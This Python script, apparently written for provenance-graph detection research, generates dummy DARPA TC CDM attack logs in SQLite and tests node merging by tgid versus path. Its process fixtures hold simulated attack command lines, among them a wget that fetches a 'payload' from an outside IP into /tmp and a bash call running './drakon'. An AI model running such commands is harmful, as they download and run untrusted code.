"""
DARPA TC E3 THEIA 6r 형태의 더미 CDM 로그를 SQLite(.db)로 생성.
실행: python generate_dummy.py  ->  ./cdm_dummy.db
"""

import json
import os
import random
import sqlite3
import uuid as uuidlib
from datetime import datetime, timedelta, timezone

DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cdm_dummy.db")
random.seed(20260824)

HOST_ID = "0A00063C-5254-00F0-0D60-000000000070"

# CDM uuid 접미사 규약(원본 관찰값)
SFX_EVENT, SFX_SUBJECT, SFX_FILE = "000000000010", "000000000020", "000000000000"
SFX_NETFLOW, SFX_MEMORY, SFX_PRINCIPAL = "000000000040", "000000000050", "000000000060"

DDL = """
DROP TABLE IF EXISTS cdm_log;
CREATE TABLE cdm_log (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    datum_type TEXT NOT NULL,
    uuid TEXT,
    -- Event
    subject_uuid TEXT,
    predicate_object_uuid TEXT,
    predicate_object2_uuid TEXT,
    timestamp_nanos INTEGER,
    event_type TEXT,
    event_properties TEXT,
    classification_role TEXT,
    timestamp_utc TEXT,
    -- NetFlowObject
    local_address TEXT,
    local_port INTEGER,
    remote_address TEXT,
    remote_port INTEGER,
    -- FileObject
    inode INTEGER,
    filename TEXT,
    -- Subject
    parent_subject_uuid TEXT,
    local_principal_uuid TEXT,
    start_timestamp_nanos INTEGER,
    cmd_line TEXT,
    tgid INTEGER,
    cid INTEGER,
    path TEXT,
    ppid INTEGER,
    -- Principal
    principal_type TEXT,
    principal_host_id TEXT,
    user_id TEXT,
    username TEXT,
    group_ids TEXT,
    principal_properties TEXT,
    -- 라벨링
    scenario_id TEXT,
    is_attack INTEGER,
    -- 그래프 전처리
    graph_node_type TEXT,
    graph_node_key TEXT,
    graph_node_label TEXT
);
CREATE INDEX idx_uuid       ON cdm_log(uuid);
CREATE INDEX idx_datum      ON cdm_log(datum_type);
CREATE INDEX idx_ts         ON cdm_log(timestamp_nanos);
CREATE INDEX idx_subj       ON cdm_log(subject_uuid);
CREATE INDEX idx_obj1       ON cdm_log(predicate_object_uuid);
CREATE INDEX idx_nodekey    ON cdm_log(graph_node_key);
"""

COLUMNS = [
    "datum_type", "uuid", "subject_uuid", "predicate_object_uuid",
    "predicate_object2_uuid", "timestamp_nanos", "event_type", "event_properties",
    "classification_role", "timestamp_utc", "local_address", "local_port",
    "remote_address", "remote_port", "inode", "filename", "parent_subject_uuid",
    "local_principal_uuid", "start_timestamp_nanos", "cmd_line", "tgid", "cid",
    "path", "ppid", "principal_type", "principal_host_id", "user_id", "username",
    "group_ids", "principal_properties", "scenario_id", "is_attack",
    "graph_node_type", "graph_node_key", "graph_node_label",
]


def new_uuid(suffix):
    h = uuidlib.uuid4().hex.upper()
    return f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{suffix}"


BASE = datetime(2018, 4, 10, 18, 0, 0, tzinfo=timezone.utc)


def ns(day_offset, seconds):
    dt = BASE + timedelta(days=day_offset, seconds=seconds)
    return int(dt.timestamp() * 1_000_000_000)


def to_utc(nanos):
    dt = datetime.fromtimestamp(nanos / 1e9, tz=timezone.utc)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f") + "Z"


# ---------------------------------------------------------------------------
# 시나리오 정의 (기존 앱의 scenario_id 체계에 맞춤)
# ---------------------------------------------------------------------------
SCENARIOS = {
    "10303": {"label": "3.3", "label_name": "Firefox Backdoor / Drakon In-Memory", "day": 0},
    "10311": {"label": "3.11", "label_name": "Browser Extension w/ Drakon Dropper", "day": 1},
    "10406": {"label": "4.6", "label_name": "Phishing E-mail w/ Executable Attachment", "day": 2},
}

# (path, tgid, ppid, n_threads, cmdline, scenario)
PROCESS_SPECS = [
    # 병합 테스트 핵심: 같은 path 4개 subject, 그중 2개는 tgid 공유(스레드)
    ("/usr/lib/firefox/firefox", 1234, 1, 2,
     "/usr/lib/firefox/firefox -contentproc -childID 1", "10303"),
    ("/usr/lib/firefox/firefox", 5678, 1, 1,
     "/usr/lib/firefox/firefox -new-window", "10303"),
    ("/usr/lib/firefox/firefox", 9012, 1, 1,
     "/usr/lib/firefox/firefox -private", "10311"),
    ("/bin/bash", 2222, 1234, 1, "/bin/bash -c ./drakon", "10303"),
    ("/usr/bin/wget", 3333, 2222, 1,
     "wget http://141.43.176.203/payload -O /tmp/a.dat", "10303"),
    ("/usr/lib/postgresql/9.1/bin/postgres", 29137, 1489, 2,
     "/usr/lib/postgresql/9.1/bin/postgres -D /var/lib/postgresql/9.1/main", "10406"),
    ("/usr/bin/thunderbird", 4444, 1, 1, "/usr/bin/thunderbird", "10406"),
]

# (filename, inode, scenario)  — 같은 filename/다른 inode, 같은 inode/다른 filename 케이스 포함
FILE_SPECS = [
    ("/tmp/a.dat", 900001, "10303"),
    ("/tmp/b.dat", 900001, "10303"),      # rename 결과: inode 동일, 이름만 변경
    ("/etc/passwd", 131074, "10303"),
    ("/etc/passwd", 262150, "10311"),     # 같은 filename, 다른 inode
    ("/proc/3342/stat", 14647, "10406"),
    ("/home/admin/mail.eml", 771002, "10406"),
    ("/tmp/tmp.XXaZ1", 880123, "10311"),
    ("/tmp/tmp.YYbQ7", 880999, "10311"),  # rename 결과: inode도 다른 케이스
]

NETFLOW_SPECS = [
    ("128.55.12.110", 47570, "141.43.176.203", 80, "10303"),
    ("128.55.12.110", 47612, "141.43.176.203", 443, "10303"),
    ("128.55.12.110", 50001, "65.214.39.56", 80, "10311"),
    ("128.55.12.110", 50210, "162.66.239.75", 8080, "10406"),
]

PRINCIPAL_SPECS = [
    ("PRINCIPAL_LOCAL", "0", "root", ["0"]),
    ("PRINCIPAL_LOCAL", "1000", "admin", ["1000", "4", "27"]),
    ("PRINCIPAL_LOCAL", "108", "postgres", ["113"]),
]

FILE_EVENTS = ["EVENT_OPEN", "EVENT_READ", "EVENT_WRITE", "EVENT_CLOSE",
               "EVENT_UNLINK", "EVENT_MODIFY_FILE_ATTRIBUTES"]
NET_EVENTS = ["EVENT_CONNECT", "EVENT_SENDTO", "EVENT_RECVFROM",
              "EVENT_SENDMSG", "EVENT_RECVMSG"]
PROC_EVENTS = ["EVENT_CLONE", "EVENT_EXECUTE"]
MEM_EVENTS = ["EVENT_MPROTECT", "EVENT_MMAP"]

RULE_POOL = ["R_GROUND_TRUTH_TIME_CONTEXT", "R_SHARED_DRAKON_NETWORK",
             "R_SUSPICIOUS_WRITE_EXEC", "R_KNOWN_C2_ADDRESS"]
ROLE_POOL = ["process_context", "file_access", "network_flow", "memory_context"]


def build_rows():
    rows = []

    def add(**kw):
        rows.append({c: kw.get(c) for c in COLUMNS})

    # ---------------- Principal ----------------
    principals = []
    for ptype, uid, uname, gids in PRINCIPAL_SPECS:
        pu = new_uuid(SFX_PRINCIPAL)
        principals.append(pu)
        add(datum_type="Principal", uuid=pu, principal_type=ptype,
            principal_host_id=HOST_ID, user_id=uid, username=uname,
            group_ids=json.dumps(gids),
            principal_properties=json.dumps({"map": {}}),
            is_attack=1, scenario_id=None,
            graph_node_type="PRINCIPAL",
            graph_node_key=f"PRINCIPAL:{uid}", graph_node_label=uname)

    # ---------------- Subject ----------------
    # subjects[i] = dict(uuid, tgid, path, scenario, day)
    subjects = []
    tgid_to_parent = {}
    cid_seq = 10000
    for path, tgid, ppid, n_threads, cmdline, sc in PROCESS_SPECS:
        parent_uuid = new_uuid(SFX_SUBJECT)   # 부모는 별도 레코드 없이 참조만(미해석 케이스)
        tgid_to_parent[tgid] = parent_uuid
        day = SCENARIOS[sc]["day"]
        for t in range(n_threads):
            su = new_uuid(SFX_SUBJECT)
            cid_seq += 1
            cid = tgid if t == 0 else cid_seq
            start = ns(day, random.randint(0, 600))
            add(datum_type="Subject", uuid=su,
                parent_subject_uuid=parent_uuid,
                local_principal_uuid=random.choice(principals),
                start_timestamp_nanos=start, cmd_line=cmdline,
                tgid=tgid, cid=cid, path=path, ppid=ppid,
                scenario_id=sc, is_attack=1,
                graph_node_type="PROCESS",
                graph_node_key=f"PROCESS:{tgid}", graph_node_label=path)
            subjects.append({"uuid": su, "tgid": tgid, "path": path,
                             "scenario": sc, "day": day})

    # ---------------- FileObject ----------------
    files = []
    for fname, ino, sc in FILE_SPECS:
        fu = new_uuid(SFX_FILE)
        add(datum_type="FileObject", uuid=fu, inode=ino, filename=fname,
            scenario_id=sc, is_attack=1,
            graph_node_type="FILE",
            graph_node_key=f"FILE:{ino}", graph_node_label=fname)
        files.append({"uuid": fu, "inode": ino, "filename": fname, "scenario": sc})

    # # rename 쌍: (old, new) -> 원본 레코드에 없는 데이터 타입
    # rename_pairs = [(files[0], files[1]), (files[6], files[7])]

    # ---------------- NetFlowObject ----------------
    netflows = []
    for la, lp, ra, rp, sc in NETFLOW_SPECS:
        nu = new_uuid(SFX_NETFLOW)
        add(datum_type="NetFlowObject", uuid=nu, local_address=la, local_port=lp,
            remote_address=ra, remote_port=rp, scenario_id=sc, is_attack=1,
            graph_node_type="NETFLOW",
            graph_node_key=f"NETFLOW:{ra}:{rp}", graph_node_label=f"{ra}:{rp}")
        netflows.append({"uuid": nu, "remote": f"{ra}:{rp}", "scenario": sc})

    # ---------------- Event ----------------
    def ev(subj, etype, obj_uuid, ts, obj2_uuid=None, extra=None, role=None):
        sc = subj["scenario"]
        meta = SCENARIOS[sc]
        props = {
            "label": meta["label"],
            "label_name": meta["label_name"],
            "confidence": round(random.uniform(0.72, 0.99), 2),
            "decision_reason": "classified",
            "rule_ids": random.sample(RULE_POOL, k=random.randint(1, 2)),
            "evidence": [f"timestamp={to_utc(ts)}"],
        }
        if extra:
            props["evidence"].extend(extra)
        add(datum_type="Event", uuid=new_uuid(SFX_EVENT),
            subject_uuid=subj["uuid"], predicate_object_uuid=obj_uuid,
            predicate_object2_uuid=obj2_uuid,          # 없으면 NULL (원본의 all-zero uuid 대체)
            timestamp_nanos=ts, event_type=etype,
            event_properties=json.dumps(props, ensure_ascii=False),
            classification_role=role or random.choice(ROLE_POOL),
            timestamp_utc=to_utc(ts), scenario_id=sc, is_attack=1)

    N_EVENTS = 1500
    for _ in range(N_EVENTS):
        subj = random.choice(subjects)
        day = subj["day"]
        ts = ns(day, random.randint(600, 4 * 3600))
        kind = random.choices(["file", "net", "proc", "mem"],
                              weights=[55, 22, 13, 10])[0]

        if kind == "file":
            cands = [f for f in files if f["scenario"] == subj["scenario"]] or files
            f = random.choice(cands)
            ev(subj, random.choice(FILE_EVENTS), f["uuid"], ts,
               extra=[f"filename={f['filename']}"], role="file_access")
        elif kind == "net":
            cands = [n for n in netflows if n["scenario"] == subj["scenario"]] or netflows
            n = random.choice(cands)
            ev(subj, random.choice(NET_EVENTS), n["uuid"], ts,
               extra=[f"remote_address={n['remote'].split(':')[0]}"], role="network_flow")
        elif kind == "proc":
            # 같은 시나리오 내의 다른 프로세스만 자식/대상으로 선택
            cands = [s for s in subjects
                     # s["uuid"] != subj["uuid"] 를 넣어 자기 자신을 대상으로 하는 셀프 루프도 금지
                     if s["scenario"] == subj["scenario"] and s["uuid"] != subj["uuid"]]
            if not cands:
                continue
            child = random.choice(cands)
            ev(subj, random.choice(PROC_EVENTS), child["uuid"], ts,
               role="process_context")
        else:
            # MemoryObject는 저장하지 않음 -> 참조 대상 없는 uuid (UNRESOLVED 노드 발생)
            ev(subj, random.choice(MEM_EVENTS), new_uuid(SFX_MEMORY), ts,
               role="memory_context")

    # # rename 이벤트: obj1=이전 이름, obj2=새 이름
    # for old, new in rename_pairs:
    #     actors = [s for s in subjects if s["scenario"] == old["scenario"]]
    #     subj = random.choice(actors or subjects)
    #     ts = ns(subj["day"], random.randint(1200, 3600))
    #     ev(subj, "EVENT_RENAME", old["uuid"], ts, obj2_uuid=new["uuid"],
    #        extra=[f"from={old['filename']}", f"to={new['filename']}"],
    #        role="file_access")

    return rows


def main():
    rows = build_rows()
    conn = sqlite3.connect(DB_PATH)
    conn.executescript(DDL)
    placeholders = ",".join("?" * len(COLUMNS))
    conn.executemany(
        f"INSERT INTO cdm_log ({','.join(COLUMNS)}) VALUES ({placeholders})",
        [tuple(r[c] for c in COLUMNS) for r in rows],
    )
    conn.commit()
    report(conn)
    conn.close()
    print(f"\n생성 완료: {DB_PATH}")


# ---------------------------------------------------------------------------
# 검증용: 모드 전환 + 요약
# ---------------------------------------------------------------------------
def apply_node_key_mode(conn, mode):
    cur = conn.cursor()
    if mode == "path":
        cur.execute("UPDATE cdm_log SET graph_node_key='PROCESS:'||path,"
                    " graph_node_label=path WHERE datum_type='Subject'")
        cur.execute("UPDATE cdm_log SET graph_node_key='FILE:'||filename,"
                    " graph_node_label=filename WHERE datum_type='FileObject'")
    else:
        cur.execute("UPDATE cdm_log SET graph_node_key='PROCESS:'||tgid,"
                    " graph_node_label=path WHERE datum_type='Subject'")
        cur.execute("UPDATE cdm_log SET graph_node_key='FILE:'||inode,"
                    " graph_node_label=filename WHERE datum_type='FileObject'")
    conn.commit()


GRAPH_SQL = """
SELECT e.event_type,
       COALESCE(s.graph_node_key,  'UNRESOLVED:'||e.subject_uuid)          AS src_key,
       COALESCE(o1.graph_node_key, 'UNRESOLVED:'||e.predicate_object_uuid) AS dst_key,
       o2.graph_node_key AS dst2_key
FROM cdm_log e
LEFT JOIN cdm_log s  ON s.uuid  = e.subject_uuid           AND s.datum_type  = 'Subject'
LEFT JOIN cdm_log o1 ON o1.uuid = e.predicate_object_uuid  AND o1.datum_type IN ('FileObject','NetFlowObject','Subject')
LEFT JOIN cdm_log o2 ON o2.uuid = e.predicate_object2_uuid AND o2.datum_type IN ('FileObject','NetFlowObject','Subject')
WHERE e.datum_type = 'Event'
  AND e.timestamp_nanos >= ? AND e.timestamp_nanos < ?
"""


def summarize(conn, start, end):
    rows = conn.execute(GRAPH_SQL, (start, end)).fetchall()
    nodes, edges = set(), {}
    for etype, src, dst, dst2 in rows:
        nodes.add(src); nodes.add(dst)
        edges[(src, dst, etype)] = edges.get((src, dst, etype), 0) + 1
        if dst2:
            nodes.add(dst2)
            edges[(dst, dst2, "RENAMED_TO")] = edges.get((dst, dst2, "RENAMED_TO"), 0) + 1
    return len(nodes), len(edges), sum(edges.values())


def report(conn):
    print("=== datum_type 별 행 수 ===")
    for dt, c in conn.execute(
            "SELECT datum_type, COUNT(*) FROM cdm_log GROUP BY datum_type ORDER BY 2 DESC"):
        print(f"  {dt:<16} {c}")

    lo, hi = conn.execute(
        "SELECT MIN(timestamp_nanos), MAX(timestamp_nanos) FROM cdm_log "
        "WHERE datum_type='Event'").fetchone()
    print(f"\n시간 범위: {to_utc(lo)}  ~  {to_utc(hi)}")
    print(f"  nanos: {lo} ~ {hi}")

    print("\n=== 병합 모드별 그래프 규모 (전체 기간) ===")
    for mode in ("tgid", "path"):
        apply_node_key_mode(conn, mode)
        n, e, w = summarize(conn, lo, hi + 1)
        print(f"  [{mode:<4}] 노드 {n:>4} / 엣지 종류 {e:>4} / weight 합 {w}")

    print("\n=== 기간 필터 (하루씩) : path 모드 ===")
    for d in range(3):
        s, t = ns(d, 0), ns(d + 1, 0)
        n, e, w = summarize(conn, s, t)
        print(f"  day{d} ({to_utc(s)[:10]}) 노드 {n:>4} / 엣지 {e:>4} / weight {w}")

    apply_node_key_mode(conn, "tgid")   # 기본 모드로 복귀
    print("\n(기본 모드 tgid 로 복귀)")


if __name__ == "__main__":
    main()

"""
tgid 모드보다 path 모드의 노드 수가 적어야 하고(tgid 다른 firefox 3노드가 → 1노드로 합쳐져야 하므로, /etc/passwd 2노드 → 1노드)
weight 합은 같아야 하며(엣지 유실 없음)
rename은 실제로 inode를 보존하므로 /tmp/a.dat와 /tmp/b.dat가 inode 900001로 같음 (같은 디스크에 위치)
그래서 tgid(=inode) 모드에서는 rename 엣지가 셀프 루프가 되고, path(=filename) 모드에서는 두 노드가 정상 분리 
/tmp/tmp.XXaZ1 → tmp.YYbQ7 쌍은 inode가 달라 위와 반대로 동작함
"""